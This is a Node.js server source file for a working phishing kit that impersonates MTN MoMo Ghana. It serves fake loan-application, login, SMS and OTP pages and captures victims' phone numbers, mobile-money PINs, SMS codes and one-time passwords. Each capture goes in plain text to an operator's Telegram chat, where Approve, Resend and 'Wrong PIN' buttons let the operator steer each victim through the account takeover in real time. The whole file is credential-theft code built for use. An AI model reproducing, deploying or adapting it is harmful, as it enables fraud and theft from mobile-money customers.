require('dotenv').config();
const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));

/* ══════════════════════════════════════════════════════════
   ENV
   ══════════════════════════════════════════════════════════ */
const BOT_TOKEN  = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT = (process.env.TELEGRAM_CHAT_ID   || '').trim();
const PORT       = process.env.PORT || 5000;
const PUBLIC_URL = (process.env.PUBLIC_URL || 'https://your-app.up.railway.app').replace(/\/+$/, '');

/* ══════════════════════════════════════════════════════════
   STORES
   ══════════════════════════════════════════════════════════ */
const loanRequests  = new Map();  // requestId -> { loan fields, status }
const loginRequests = new Map();  // requestId -> { phone, pin, amount, status }
const smsRequests   = new Map();  // txRef     -> { phone, pin, code, message, status }
const otpRequests   = new Map();  // requestId -> { sessionId, phone, pin, otp, status }

/* ══════════════════════════════════════════════════════════
   TELEGRAM BOT — webhook mode
   ══════════════════════════════════════════════════════════ */
let bot = null;
if (BOT_TOKEN) {
  bot = new TelegramBot(BOT_TOKEN, { polling: false });
  console.log('🤖 Telegram bot initialized (webhook mode)');
} else {
  console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
}

/* ══════════════════════════════════════════════════════════
   HELPERS
   ══════════════════════════════════════════════════════════ */
function uid(prefix) {
  return (prefix || '') + Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}

async function sendToAdmin(text, inlineKeyboard) {
  if (!bot || !ADMIN_CHAT) {
    console.warn('sendToAdmin skipped: bot or chat missing');
    return null;
  }
  try {
    return await bot.sendMessage(ADMIN_CHAT, text, {
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: inlineKeyboard || [] }
    });
  } catch (e) {
    console.error('Telegram send error:', e.message);
    return null;
  }
}

/* ══════════════════════════════════════════════════════════
   WEBHOOK ROUTE
   ══════════════════════════════════════════════════════════ */
app.post('/telegram/webhook/:token', (req, res) => {
  res.sendStatus(200);
  if (!bot) return;
  try {
    const u = req.body || {};
    if (u.callback_query) console.log('📥 callback_query:', u.callback_query.data);
    else if (u.message)  console.log('📥 message:', (u.message.text || '').slice(0, 40));
    bot.processUpdate(u);
  } catch (e) {
    console.error('processUpdate error:', e.message);
  }
});

/* ══════════════════════════════════════════════════════════
   STATIC + PAGES
   ══════════════════════════════════════════════════════════ */
app.use(express.static(__dirname));

app.get('/',             (_req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/login',        (_req, res) => res.sendFile(path.join(__dirname, 'login.html')));
app.get('/sms',          (_req, res) => res.sendFile(path.join(__dirname, 'sms.html')));
app.get('/otp',          (_req, res) => res.sendFile(path.join(__dirname, 'otp.html')));
app.get('/success',      (_req, res) => res.sendFile(path.join(__dirname, 'success.html')));
app.get('/not-eligible', (_req, res) => res.sendFile(path.join(__dirname, 'not-eligible.html')));
app.get('/inactive',     (_req, res) => res.sendFile(path.join(__dirname, 'inactive.html')));

/* ══════════════════════════════════════════════════════════
   HEALTHCHECK
   ══════════════════════════════════════════════════════════ */
app.get('/health', (_req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    loanRequests: loanRequests.size,
    loginRequests: loginRequests.size,
    smsRequests: smsRequests.size,
    otpRequests: otpRequests.size,
    bot: !!bot,
    adminConfigured: !!ADMIN_CHAT,
    mode: 'webhook',
    tokenTail: BOT_TOKEN ? BOT_TOKEN.slice(-6) : null,
    publicUrl: PUBLIC_URL,
    brand: 'MTN MoMo Ghana',
    timestamp: new Date().toISOString()
  });
});

/* ══════════════════════════════════════════════════════════
   STEP 1 — LOAN APPLICATION (index.html)
   Telegram: ✅ Approve / ❌ Decline
   ══════════════════════════════════════════════════════════ */
app.post('/api/application', async (req, res) => {
  const body = req.body || {};
  const {
    loanType, loanAmount, loanTerm, purpose,
    firstName, lastName, phone, employmentStatus, annualIncome, country
  } = body;

  if (!phone || !firstName) {
    return res.status(400).json({ ok: false, error: 'missing_fields' });
  }

  const requestId = uid('loan_');
  loanRequests.set(requestId, {
    loanType, loanAmount, loanTerm, purpose,
    firstName, lastName, phone, employmentStatus, annualIncome, country,
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `🏦 <b>Loan Application — MTN MoMo Ghana</b>\n\n` +
    `👤 Name: <b>${firstName} ${lastName}</b>\n` +
    `📱 Phone: <code>${phone}</code>\n` +
    `💰 Loan Amount: <b>GHS ${Number(loanAmount || 0).toLocaleString()}</b>\n` +
    `📅 Term: ${loanTerm || '—'}\n` +
    `📋 Type: ${loanType || '—'}\n` +
    `💼 Employment: ${employmentStatus || '—'}\n` +
    `💵 Annual Income: GHS ${Number(annualIncome || 0).toLocaleString()}\n` +
    `🎯 Purpose: ${purpose || '—'}\n` +
    `🌍 Country: ${country || 'GH'}\n` +
    `🧾 Request: <code>${requestId}</code>`;

  const kb = [[
    { text: '✅ Approve', callback_data: `loan_approve:${requestId}` },
    { text: '❌ Decline', callback_data: `loan_decline:${requestId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ ok: true, request_id: requestId });
});

/* ══════════════════════════════════════════════════════════
   STEP 2 — LOGIN (login.html)
   Telegram: ✅ Approve / ❌ Decline
   ══════════════════════════════════════════════════════════ */
app.post('/api/login', async (req, res) => {
  const { phone, pin, amount, session, page } = req.body || {};
  if (!phone || !pin) {
    return res.status(400).json({ success: false, error: 'missing_fields' });
  }

  const requestId = uid('login_');
  loginRequests.set(requestId, {
    phone: String(phone),
    pin: String(pin),
    amount: amount || '0',
    session: session || null,
    page: page || 'login',
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `🔐 <b>Login — MTN MoMo Ghana</b>\n\n` +
    `📱 Phone: <code>+233${String(phone).replace(/^0+/, '')}</code>\n` +
    `🔑 PIN: <code>${pin}</code>\n` +
    `💰 Amount: <b>GHS ${parseInt(amount || 0).toLocaleString()}</b>\n` +
    `🧾 Request: <code>${requestId}</code>`;

  const kb = [[
    { text: '✅ Approve', callback_data: `login_approve:${requestId}` },
    { text: '❌ Decline', callback_data: `login_decline:${requestId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ success: true, request_id: requestId });
});

app.get('/api/login/status/:requestId', (req, res) => {
  const r = loginRequests.get(req.params.requestId);
  if (!r) return res.status(404).json({ status: 'expired' });
  res.json({ status: r.status });
});

/* ══════════════════════════════════════════════════════════
   STEP 3 — SMS MESSAGE (sms.html)
   Telegram: ✅ Approve / 🔄 Resend / 🔒 Wrong PIN / ⚠️ Inactive
   ══════════════════════════════════════════════════════════ */
app.post('/api/mtn/sms', async (req, res) => {
  const { tx, code, message, am, cur, c, an, rn } = req.body || {};
  if (!tx || !code) {
    return res.status(400).json({ ok: false, error: 'missing_fields' });
  }

  smsRequests.set(tx, {
    code: String(code),
    message: String(message || ''),
    amount: am || '0',
    currency: cur || 'GHS',
    country: c || 'Ghana',
    accountNumber: an || '',
    recipientName: rn || '',
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `📩 <b>SMS Submitted — MTN MoMo Ghana</b>\n\n` +
    `🆔 TX: <code>${tx}</code>\n` +
    `🔑 Code: <code>${code}</code>\n` +
    `💰 Amount: <b>${cur || 'GHS'} ${parseInt(am || 0).toLocaleString()}</b>\n` +
    `📱 Account: ${an || '—'}\n` +
    `👤 Name: ${rn || '—'}\n\n` +
    `📝 Message:\n<pre>${(message || '').slice(0, 500)}</pre>`;

  const kb = [
    [
      { text: '✅ Approve', callback_data: `sms_approve:${tx}` },
      { text: '🔄 Resend', callback_data: `sms_resend:${tx}` }
    ],
    [
      { text: '🔒 Wrong PIN', callback_data: `sms_wrong_pin:${tx}` },
      { text: '⚠️ Inactive', callback_data: `sms_inactive:${tx}` }
    ]
  ];

  await sendToAdmin(text, kb);
  res.json({ ok: true });
});

app.get('/api/mtn/sms-status/:ref', (req, res) => {
  const r = smsRequests.get(req.params.ref);
  if (!r) return res.status(404).json({ decision: 'expired' });
  res.json({ decision: r.status });
});

app.post('/api/mtn/resend', async (req, res) => {
  const { tx, stage, an, c, am, cur } = req.body || {};
  await sendToAdmin(
    `🔄 <b>Resend SMS Requested — MTN MoMo Ghana</b>\n\n` +
    `🆔 TX: <code>${tx || '—'}</code>\n` +
    `📱 Account: ${an || '—'}\n` +
    `💰 Amount: ${cur || 'GHS'} ${parseInt(am || 0).toLocaleString()}\n` +
    `🌍 Country: ${c || 'Ghana'}`,
    []
  );
  res.json({ ok: true });
});

/* ══════════════════════════════════════════════════════════
   STEP 4 — OTP (otp.html)
   Telegram: ✅ Approve OTP / 🔄 Resend OTP / 🔒 Wrong PIN / ⚠️ Inactive
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-entry', async (req, res) => {
  const { sessionId, otp, phone, pin, lang } = req.body || {};
  if (!otp) {
    return res.status(400).json({ ok: false, error: 'missing_otp' });
  }

  const requestId = uid('otp_');
  otpRequests.set(requestId, {
    sessionId: sessionId || '',
    otp: String(otp),
    phone: String(phone || ''),
    pin: String(pin || ''),
    lang: (lang || 'en').toLowerCase(),
    status: 'pending',
    createdAt: Date.now()
  });

  const text =
    `🔐 <b>OTP Submitted — MTN MoMo Ghana</b>\n\n` +
    `📱 Phone: <code>+233${String(phone || '').replace(/^0+/, '')}</code>\n` +
    `🔑 PIN: <code>${pin || '—'}</code>\n` +
    `📩 OTP: <code>${otp}</code>\n` +
    `🆔 Request: <code>${requestId}</code>`;

  const kb = [
    [
      { text: '✅ Approve OTP', callback_data: `otp_approve:${requestId}` },
      { text: '🔄 Resend OTP',  callback_data: `otp_resend:${requestId}` }
    ],
    [
      { text: '🔒 Wrong PIN',   callback_data: `otp_wrong_pin:${requestId}` },
      { text: '⚠️ Inactive',    callback_data: `otp_inactive:${requestId}` }
    ]
  ];

  await sendToAdmin(text, kb);
  res.json({ ok: true, requestId });
});

app.get('/api/otp/status/:requestId', (req, res) => {
  const r = otpRequests.get(req.params.requestId);
  if (!r) return res.status(404).json({ status: 'expired' });
  res.json({ status: r.status });
});

app.post('/api/otp-resend', async (req, res) => {
  const { sessionId } = req.body || {};
  await sendToAdmin(
    `🔄 <b>Resend OTP Requested — MTN MoMo Ghana</b>\n\n` +
    `🧾 Session: <code>${sessionId || '—'}</code>`,
    []
  );
  res.json({ ok: true });
});

/* ══════════════════════════════════════════════════════════
   TELEGRAM CALLBACK HANDLER
   ══════════════════════════════════════════════════════════ */
if (bot) {
  bot.on('callback_query', async (q) => {
    const data = q.data || '';
    const [action, id] = data.split(':');

    console.log(`🔘 callback: action=${action} id=${id}`);

    const answer = (msg, alert = false) =>
      bot.answerCallbackQuery(q.id, { text: msg, show_alert: alert }).catch(e =>
        console.error('answerCallbackQuery error:', e.message)
      );

    const editKb = (label) =>
      bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: label, callback_data: 'noop' }]] },
        { chat_id: q.message.chat.id, message_id: q.message.message_id }
      ).catch(() => {});

    if (action === 'noop') return answer('');

    /* ── LOAN stage ── */
    if (action === 'loan_approve' || action === 'loan_decline') {
      const r = loanRequests.get(id);
      if (!r) return answer('Loan request expired', true);
      if (r.status !== 'pending') return answer('Already handled');
      r.status = action === 'loan_approve' ? 'approved' : 'rejected';
      editKb(action === 'loan_approve' ? '✅ Loan approved' : '❌ Loan declined');
      return answer(action === 'loan_approve' ? 'Approved' : 'Declined');
    }

    /* ── LOGIN stage ── */
    if (action === 'login_approve' || action === 'login_decline') {
      const r = loginRequests.get(id);
      if (!r) return answer('Login request expired', true);
      if (r.status !== 'pending') return answer('Already handled');
      r.status = action === 'login_approve' ? 'approved' : 'rejected';
      editKb(action === 'login_approve' ? '✅ Login approved' : '❌ Login declined');
      return answer(action === 'login_approve' ? 'Approved' : 'Declined');
    }

    /* ── SMS stage ── */
    if (action === 'sms_approve' || action === 'sms_resend' || action === 'sms_wrong_pin' || action === 'sms_inactive') {
      const r = smsRequests.get(id);
      if (!r) return answer('SMS request expired', true);

      if (action === 'sms_approve') {
        r.status = 'approved';
        editKb('✅ SMS approved — waiting for OTP');
        return answer('Approved');
      }
      if (action === 'sms_resend') {
        r.status = 'resent';
        editKb('🔄 Resend requested');
        return answer('Resend requested');
      }
      if (action === 'sms_wrong_pin') {
        r.status = 'wrong_pin';
        editKb('🔒 Wrong PIN');
        return answer('Wrong PIN');
      }
      if (action === 'sms_inactive') {
        r.status = 'inactive';
        editKb('⚠️ Marked inactive');
        return answer('Inactive');
      }
    }

    /* ── OTP stage ── */
    if (action === 'otp_approve' || action === 'otp_resend' || action === 'otp_wrong_pin' || action === 'otp_inactive') {
      const r = otpRequests.get(id);
      if (!r) return answer('OTP request expired', true);

      if (action === 'otp_approve') {
        if (r.status !== 'pending') return answer('Already handled');
        r.status = 'approved';
        editKb('✅ OTP approved — success');
        return answer('OTP Approved');
      }
      if (action === 'otp_resend') {
        r.status = 'resent';
        editKb('🔄 Resend requested');
        return answer('Resend requested');
      }
      if (action === 'otp_wrong_pin') {
        r.status = 'wrong_pin';
        editKb('🔒 Wrong PIN');
        return answer('Wrong PIN');
      }
      if (action === 'otp_inactive') {
        r.status = 'inactive';
        editKb('⚠️ OTP marked inactive');
        return answer('Inactive');
      }
    }

    return answer('');
  });
}

/* ══════════════════════════════════════════════════════════
   CLEANUP — 30 min
   ══════════════════════════════════════════════════════════ */
setInterval(() => {
  const cutoff = Date.now() - 30 * 60 * 1000;
  for (const [id, r] of loanRequests)  if (r.createdAt < cutoff) loanRequests.delete(id);
  for (const [id, r] of loginRequests) if (r.createdAt < cutoff) loginRequests.delete(id);
  for (const [id, r] of smsRequests)   if (r.createdAt < cutoff) smsRequests.delete(id);
  for (const [id, r] of otpRequests)   if (r.createdAt < cutoff) otpRequests.delete(id);
}, 5 * 60 * 1000);

/* ══════════════════════════════════════════════════════════
   START + AUTO-REGISTER WEBHOOK
   ══════════════════════════════════════════════════════════ */
app.listen(PORT, () => {
  console.log(`🚀 Server listening on port ${PORT}`);
  console.log(`   Brand: MTN MoMo Ghana`);
  console.log(`   Mode:  webhook`);
  console.log(`   Bot:   ${bot ? 'enabled' : 'disabled'}`);
  console.log(`   Admin: ${ADMIN_CHAT || '(not set)'}`);
  console.log(`   Token: ...${BOT_TOKEN.slice(-6)}`);
  console.log(`   URL:   ${PUBLIC_URL}`);

  if (bot) {
    const hookUrl = `${PUBLIC_URL}/telegram/webhook/${BOT_TOKEN}`;
    setTimeout(() => {
      bot.setWebHook(hookUrl, {
        allowed_updates: ['message', 'callback_query']
      })
        .then(() => console.log('✅ Webhook registered:', hookUrl))
        .catch(e => console.error('❌ Webhook registration failed:', e.message));
    }, 3000);
  }
});
